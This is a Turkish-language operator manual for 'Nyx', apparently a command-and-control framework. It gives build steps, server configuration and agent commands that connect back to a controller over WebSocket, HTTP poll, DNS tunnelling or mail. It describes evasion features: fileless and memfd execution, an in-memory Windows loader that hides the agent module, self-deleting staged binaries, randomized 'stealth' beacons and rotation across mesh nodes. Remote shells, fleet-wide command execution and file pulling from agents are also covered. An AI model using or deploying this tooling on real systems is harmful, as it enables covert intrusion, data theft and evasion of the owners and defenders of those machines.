# Kullanım kılavuzu

Bu belge günlük kullanım içindir: sunucuyu ayağa kaldırma, UI, agent enrollment,
taşımalar, beacon, mesh, fileless ve sorun giderme.

---

## 1. Gereksinimler ve derleme

- Rust stable (`x86_64-pc-windows-msvc` veya Linux), Windows 10/11 / Linux.
- Sağlık kontrolü / API için curl; uzaktan erişim için SSH.
- Podman + cloudflared stack: `scripts/stack.ps1` (Windows) / `scripts/stack.sh` (Linux/macOS).
- Windows in-memory loader için MSVC C++ araçları (Visual Studio Build Tools).

```powershell
.\build.ps1            # release
.\build.ps1 -Test      # release + tüm testler
```

```bash
./build.sh
./build.sh --test
```

Çıktılar: `rust/target/release/{nyx-server,nyx-agent,nyx-admin,nyx-tui,nyx-view}.exe`.

Windows loader ayrıca derlenir:

```powershell
powershell -ExecutionPolicy Bypass -File rust\tools\winmap\build.ps1
# -> rust\tools\winmap\nyx-winmap.exe
```

---

## 2. Sunucu yapılandırması

Tüm ayarlar tek TOML dosyasından gelir. Örnek: `nyx.example.toml` → `nyx.toml`.
**Dosya yolu, config dosyasının bulunduğu klasöre göre çözülür.**
Komut satırı bayrakları config'i ezer; config yoksa çalışır varsayılanlar kullanılır
(`--config nyx.toml` varsayılan).

Başlatma koşulları:

- `[server] token` **zorunlu** (ya da `--token` / `NYX_TOKEN`); yoksa sunucu çıkar.
- `admin_keys` dosyası **var olmalı** (boş olabilir; içindeki anahtarlar yalnızca
  `nyx-admin` içindir). Yoksa sunucu çıkar.
- `[ui] token` boşsa REST API kapalıdır; agent kanalları çalışmaya devam
  eder.

### `[server]`

| Alan | Varsayılan | Açıklama |
|---|---|---|
| `bind` / `port` | `0.0.0.0` / `8080` | Agent WS/poll (admin bu portta değil). |
| `admin_bind` / `admin_port` | `127.0.0.1` / `port+3` | Admin WS kanalı; varsayılan loopback. `--no-admin` ile kapatılır. |
| `tcp_port` | — | Ham TCP agent dinleyicisi; verilmezse açılmaz. `0` = boş port. |
| `tcp_only` | `false` | UDP dinleyicilerini (DNS + beacon) kapatır; her şey TCP. |
| `gateway_bind` / `gateway_port` | `0.0.0.0` / `port+1` | Provisioning gateway (Noise XK). |
| `dns_bind` / `dns_port` | `0.0.0.0` / `5353` | DNS TXT tüneli (UDP). `0` = boş port. |
| `default_transport` | `poll` | Provisioning kaydı olmayan agent'a verilen taşıma. |
| `token` | — | Agent'ların paylaştığı bearer token. **Zorunlu.** |
| `admin_keys` | `authorized_keys` | `nyx-admin` için ed25519 açık anahtar dosyası. |
| `db` | `nyx.db` | SQLite provisioning kayıtları. |
| `session_db` / `identity_db` | `db` yanında | redb oturum/kimlik dosyaları. |
| `noise_key` | `nyx-server.key` | Sunucunun Noise statik anahtarı (yoksa üretilir). |
| `campaign` | `default` | Handshake prologue'u; agent ile **aynı** olmalı. |
| `public_host` | otomatik | Enrollment komutunda görünecek adres. |
| `dns_suffix` | `nyxt` | DNS tüneli son eki. |
| `beacon_port` | `0` | Offline beacon UDP portu; `0` = boş port. |
| `agent_binary` | `nyx-agent.exe` | `/stage/{token}` üzerinden sunulacak agent ikilisi. |
| `downloads_dir` | `downloads` | İndirilen dosyaların birleştirildiği klasör. |
| `log_file` | `nyx-server.log` | Düz metin log. |
| `session_ttl_secs` | `43200` | Oturum token ömrü (her check-in'de yenilenir). |
| `enroll_ttl_secs` | `3600` | Enrollment token ömrü. |
| `enroll_token` | — | Açılışta hazır enrollment token (otomasyon). |

### `[ui]`

| Alan | Varsayılan | Açıklama |
|---|---|---|
| `bind` | `127.0.0.1` | Operatör arayüzü; varsayılan sadece loopback. |
| `port` | `port+2` | UI/API portu. |
| `allow` | `[]` | Ek izinli kaynak IP/CIDR (dış ağa açacaksan doldur). |
| `token` | — | UI ve REST API bearer token'ı. **Boşsa UI kapalıdır.** |

### `[firewall]`

| Alan | Varsayılan | Açıklama |
|---|---|---|
| `mode` | `off` | `off` \| `native` \| `iptables` |
| `allow` | `[]` | Geçerli kaynaklar (IP veya CIDR). |
| `allow_loopback` | `true` | Loopback her zaman açık (SSH tüneli için). |
| `ports` | `[]` | iptables modunda korunacak portlar (boş = tümü). |
| `chain` | `NYX_SERVER` | iptables zinciri. |

- `native`: her bağlantıda kaynak IP kontrol edilir (uygulama içi).
- `iptables`: açılışta kural yazılır, çıkışta geri alınır (Linux).

### `[mail]`

`[server]` altındaki `mail-*` bayraklarının config karşılığı:

```toml
[mail]
smtp = "127.0.0.1:25"
read = "imap://127.0.0.1:143"   # veya pop://127.0.0.1:110
user = "nyx"
pass = "..."
address = "server@nyx.local"
# agent_imap / agent_pop: agent'a verilecek kutu adresleri
```

### `[mesh]`

```toml
[mesh]
node = "lab-1"                   # varsayılan: hostname
secret = "ortak-anahtar"         # tüm node'larda aynı; boş = mesh kapalı
listen_port = 8090               # 0 = boş port
peers = ["10.0.0.2:8090", "10.0.0.3:8090"]
```

---

## 3. Sunucuyu çalıştırma

```powershell
rust\target\release\nyx-server.exe --config nyx.toml
```

Açılışta:

```
noise public key: <64 hex>
provisioning gateway up bind=0.0.0.0 port=8081 default_transport=ws
ready: ws/poll on 8080, gateway on 8081, ui on 8082
```

- `noise public key` → agent'a `--server-pubkey` olarak verilir.
- Log yalnızca bağlantı/oturum olaylarını yazar; her kare için `--debug`.
- Servis olarak çalıştırmak için NSSM/PowerShell servis sarmalayıcı kullanılabilir.

Portlar (varsayılan):

| Port | Ne |
|---|---|
| 8080 TCP | Agent WS + HTTP long-poll |
| 8081 TCP | Provisioning gateway (Noise XK) |
| 8082 TCP | UI + REST API (loopback) |
| 8083 TCP | Admin kanalı (loopback) |
| 8084 TCP | Ham TCP agent dinleyicisi (yalnızca `tcp_port` verilince) |
| 5353 UDP | DNS tüneli (`--tcp-only` ile kapanır) |
| 8090 TCP | Mesh bağlantıları |
| rastgele UDP | Offline beacon (`--tcp-only` ile kapanır) |

---

## 4. UI erişimi

UI **varsayılan olarak yalnızca 127.0.0.1** dinler. Uzaktan:

```bash
ssh -L 8082:127.0.0.1:8082 kullanici@sunucu
```

Web tabanlı UI kaldırıldı. Etkileşimli yönetim için **`nyx-tui`** kullan:

```bash
nyx-tui --server ws://127.0.0.1:8080     # aynı /admin kanalı, SSH anahtarıyla auth
```

Kısayollar: `↑/↓` veya `j/k` gez, `Space` seç (çoklu), `c` seçili agent(lar)a komut gönder,
`/` arama (vim tarzı filtre), `t` tag filtresi, `r` yenile, `?` yardım, `q` çık.
Headless mod: `nyx-tui --once` agent listesini JSON olarak basar.
Script/otomasyon için tek-atım JSON CLI'ı `nyx-admin --json ...` aynen kullanılabilir.
Sağlık kontrolü: `curl http://127.0.0.1:8082/api/health`

- Operatör token'ı `[ui] token` (veya `--ui-token`).

Dış ağa açmak isterseniz (önerilmez):

```toml
[ui]
bind = "0.0.0.0"
allow = ["10.0.0.0/8"]
```

---

## 5. Enrollment (yeni agent)

Agent ilk kaydı bir **enrollment token** ile yapar. Token tek kullanımlıktır ve
varsayılan 1 saat geçerlidir.

### UI'dan

**New agent** → işletim sistemi seç:

- **Windows · staged** — PowerShell, agent'ı `%TEMP%`'e indirir, `NYX_FILELESS=1`
  ve `--self-delete` ile çalıştırır; işlem sonrası dosya silinir.
- **Linux · memfd** — `python3` ile indirilen ELF `memfd`'e yazılır ve
  `/proc/self/fd/N` üzerinden çalıştırılır; diske dosya çıkmaz.

Üretilen komut doğrudan kopyalanıp hedefte çalıştırılabilir.

### API'den

```powershell
$ui = "http://127.0.0.1:8082"
$h = @{ Authorization = "Bearer <ui-token>" }
$e = Invoke-RestMethod -Method Post "$ui/api/enrollments" -Headers $h -ContentType application/json -Body "{}"
$e.token; $e.serverPubkey; $e.gateway; $e.command
```

Yanıt: `token`, `ttl`, `uses`, `gateway`, `serverPubkey`, `command`,
`stageUrl`, `bootstrapWindows`, `bootstrapLinux`.

### Doğrudan agent

```powershell
nyx-agent.exe --gateway 192.168.10.103:8081 `
             --enroll <token> `
             --server-pubkey <64-hex> `
             --id lab-1 --tags web,db --debug
```

`--gateway` verilince tüm taşıma/endpoint bilgisi gateway'den gelir; diğer
endpoint bayrakları gerekmez. Agent kimliği `--id` ile sabitlenmezse makine
kimliğinden üretilir.

---

## 6. Agent çalıştırma yolları

### 6.1 Gateway ile (önerilen)

```powershell
nyx-agent.exe --gateway <server>:8081 --enroll <token> --server-pubkey <hex> [--id ad]
```

İlk kayıttan sonra `nyx-agent.state` (id + session token) ve `nyx-agent.key`
(Noise statik anahtarı) **çalışma dizinine** yazılır; sonraki açılışlarda
`--enroll` gerekmez.

### 6.2 Token ile (gateway'siz, elle transport)

```powershell
# WS
nyx-agent.exe --server ws://<server>:8080 --token <token> --id lab-1

# HTTP long-poll
nyx-agent.exe --server http://<server>:8080 --token <token> --transport http-poll

# DNS tüneli
nyx-agent.exe --server ws://<server>:8080 --token <token> `
             --transport dns --dns-server <server>:5353

# Mail
nyx-agent.exe --server ws://<server>:8080 --token <token> --transport mail `
             --mail-smtp 127.0.0.1:25 --mail-read imap://127.0.0.1:143 `
             --mail-user nyx --mail-pass "..." `
             --mail-address agent1@nyx.local --mail-server-address server@nyx.local
```

### 6.3 Fileless (NYX_FILELESS=1)

`NYX_FILELESS=1` iken agent **argv'yi yok sayar** ve yapılandırmayı yalnızca
ortam değişkenlerinden okur:

| Değişken | Anlamı |
|---|---|
| `NYX_GATEWAY` | `host:port` provisioning gateway |
| `NYX_ENROLL` | enrollment token |
| `NYX_SERVER_PUBKEY` | sunucunun Noise public key'i (hex) |
| `NYX_TOKEN` | (yalnız başına yeterli değil; `--server` ortam değişkeni yok — fileless modda gateway kullanın) |
| `NYX_ID` | sabit agent kimliği (önerilir) |
| `NYX_DEBUG=1` | ayrıntılı log (yalnız stderr; diske yazmaz) |
| `NYX_FILELESS=1` | argv'siz mod; state/key dosyası yazılmaz |

Notlar:

- Fileless modda `nyx-agent.key`/`nyx-agent.state` oluşmaz; kimlik her açılışta
  yeniden üretilir. Sabit kimlik için `NYX_ID` verin.
- `--tags`, `--transport`, `--dns-server`, `--mail-*` gibi argv bayrakları
  fileless modda kullanılamaz; taşıma/endpoint bilgisi gateway provisioning'den
  gelir.

### 6.4 Windows: gerçekten bellekte (`nyx-winmap`)

Agent dosyası diske hiç yazılmadan, stdin'den okunup bellekte map edilir:

```powershell
$env:NYX_GATEWAY="127.0.0.1:8081"
$env:NYX_ENROLL="<token>"
$env:NYX_SERVER_PUBKEY="<hex>"
$env:NYX_FILELESS="1"
$env:NYX_ID="lab-1"            # opsiyonel, sabit kimlik
$env:MAP="-"
Start-Process -FilePath rust\tools\winmap\nyx-winmap.exe `
  -RedirectStandardInput rust\target\release\nyx-agent.exe -NoNewWindow
```

`cmd.exe` içinde:

```bat
set MAP=-
rust\tools\winmap\nyx-winmap.exe < rust\target\release\nyx-agent.exe
```

Doğrulanan sonuç: agent saniyeler içinde enroll olur, WebSocket açar, komut
çalıştırır; çalışma dizininde dosya oluşmaz, süreçte `agent` modülü görünmez.
Ayrıntı: [winmap.md](winmap.md).

### 6.5 Staged + self-delete

Sunucunun `/stage/{token}` uç noktası `agent_binary` dosyasını sunar. UI'ın
Windows komutu bunu kullanır: indir → `NYX_FILELESS=1` ile çalıştır →
`--self-delete` ile ikiliyi sil.

---

## 7. UI kullanımı

- **Agents** — filo listesi; filtre (transport/durum), tag, satır detayı.
  - **Run command**: tek komut, çıktı ve exit code.
  - **Console**: canlı PTY (xterm.js); sekmeyi kapatınca oturum kapanır.
  - **Tags**: `all`, `tag <ad>` hedefleri için.
  - **Beacon**: periodic/stealth ve aralık.
  - **Uninstall**: agent kendini siler ve kaydı düşer.
- **Downloads** — agent'tan dosya çekme; parçalı indirme, BLAKE3/SHA-256
  doğrulaması, mesh'te node'lara dağıtım.
- **Topics** — agent'lara konu bazlı mesaj yayınlama ve abonelik.
- **Mesh** — node listesi, uzak node üzerinden komut/görev.
- **Provisioning** — enrollment token'ları ve dağıtım komutları.
- **Settings** — UI token'ı, bağlantı bilgisi.

---

## 8. Toplu komut, PTY, batch

- UI'da hedef seçimi: tek agent, `all`, `tag`.
- `nyx-admin` terminali (isteğe bağlı): `list`, `use <id>`, `run <id> "cmd"`,
  `all "cmd"`, `tag <ad> "cmd"`, `batch <id>`, `.reset <id>`, `.exit`.
- PTY yalnızca WS üzerinden taşınır; DNS/mail taşımalarında yoktur.
- Batch komutları tek satırdır; 300 sn timeout sonrası shell yeniden başlar.

---

## 9. Beacon (kanal yokken)

Agent'ın aktif kanalı yoksa küçük, **başlıksız ve rastgele** UDP paketleri
gönderir (sabit imza/uzunluk yok). İki mod:

| Mod | Davranış |
|---|---|
| `periodic` | Sabit aralıkla (varsayılan 60 sn) ping. |
| `stealth` | Aralık × rastgele çarpan; düzenli ritim oluşmaz. |

UI'dan veya API'den:

```powershell
Invoke-RestMethod -Method Post "$ui/api/agents/<id>/beacon" -Headers $h `
  -ContentType application/json -Body '{"mode":"stealth","intervalSec":90}'
```

Beacon yalnızca kanal yokken çalışır; bağlantı kurulunca durur.

---

## 10. Mesh

Aynı `[mesh] secret` ile çalışan birden çok `nyx-server` birbirini görür:

- Her node'un UI'ında **tüm filo** listelenir.
- Agent herhangi bir node'a bağlanabilir; node kimlik/oturum bilgisini mesh
  üzerinden paylaşır (`meshCredential`).
- Uzak node'daki agent'a komut: UI Mesh görünümü veya
  `POST /api/mesh/{node}/run`.
- **Stealth rotation**: agent kanalını node'lar arasında döndürür; yanıtlar
  farklı node'lardan gelir.
- **Parçalı indirme**: dosya birden çok node'a bölünerek gönderilir, `head`
  node'da birleştirilir; her parça BLAKE3, dosya BLAKE3+SHA-256 ile doğrulanır.

Örnek iki node:

```toml
# lab-1
[mesh]
node = "lab-1"
secret = "ortak-anahtar"
listen_port = 8090
peers = ["10.0.0.2:8090"]

# lab-2
[mesh]
node = "lab-2"
secret = "ortak-anahtar"
listen_port = 8090
peers = ["10.0.0.1:8090"]
```

---

## 11. Kimlik, oturum ve güvenlik

- Agent ↔ gateway: **Noise XK**; agent sunucunun public key'ini pinler, her
  agent'ın kendi statik anahtarı vardır. Prologue = sürüm + `campaign`.
- Kayıt sonrası kanal bearer'ı oturum token'ıdır (TTL 12 saat, her check-in'de
  yenilenir; moka RAM + redb yedeği).
- Yeniden aktivasyon: bilinen kimlik anahtarıyla oturum yenilenebilir.
- İptal: `POST /api/agents/{id}/revoke` kimliği, `DELETE /api/sessions/{agent}`
  oturumu düşürür; `POST /api/agents/{id}/uninstall` agent'ı kaldırır.
- UI/API: `[ui] token` bearer; UI yalnız loopback.
- Admin kanalı: ed25519 anahtar challenge-response (`nyx-admin`).
- DNS tüneli: isimler opak etiketlerdir, çerçeveler XChaCha20 ile mühürlenir.

---

## 12. Sorun giderme

| Belirti | Kontrol |
|---|---|
| `token required` | `[server] token` dolu mu? |
| `admin keys: ... does not exist` | `admin_keys` dosyasını oluştur (boş dosya yeterli). |
| API 401 | `[ui] token` dolu mu? Authorization: Bearer başlığı doğru mu? |
| UI'ya uzaktan erişilmiyor | `[ui] bind=127.0.0.1`; SSH tüneli kullan. |
| Agent enroll olmuyor | `noise public key` ile `NYX_SERVER_PUBKEY` aynı mı? `campaign` aynı mı? Token süresi/tek kullanım? |
| `noise rejected: handshake` | Yanlış pubkey veya campaign; eski token. |
| `agent hello with a bad token` | Agent eski session token'ı kullanıyor; agent'ı yeniden enroll et veya `NYX_ID` ile sabitle. |
| Fileless agent takılıyor | `nyx-agent` derlemesinde fileless anahtar üretimi deadlock'u düzeltildi (bu sürümde); eski ikili kullanılıyorsa yeniden derle. |
| Windows'ta port çakışması | `beacon_port = 0`, `dns_port` çakışıyorsa değiştir. |
| `cargo build` "Access denied" | Çalışan server/agent ikilisini durdur. |

Log'lar: `nyx-server.log`; agent `--debug` / `NYX_DEBUG=1` ile stderr'e yazar
(diske log yazmaz).

---

## 13. Testler

```bash
cargo test  --manifest-path rust/Cargo.toml --workspace
cargo clippy --manifest-path rust/Cargo.toml --workspace --all-targets -- -D warnings
cargo fmt   --manifest-path rust/Cargo.toml --all -- --check
```

Kapsam örnekleri (`crates/nyx-parity`): enrollment/uninstall, WS+poll, DNS,
mail (mock SMTP/IMAP/POP), mesh snapshot/komut, parçalı indirme + hash
doğrulama, beacon üretimi, firewall/erişim kuralları, UI dinleyicisi.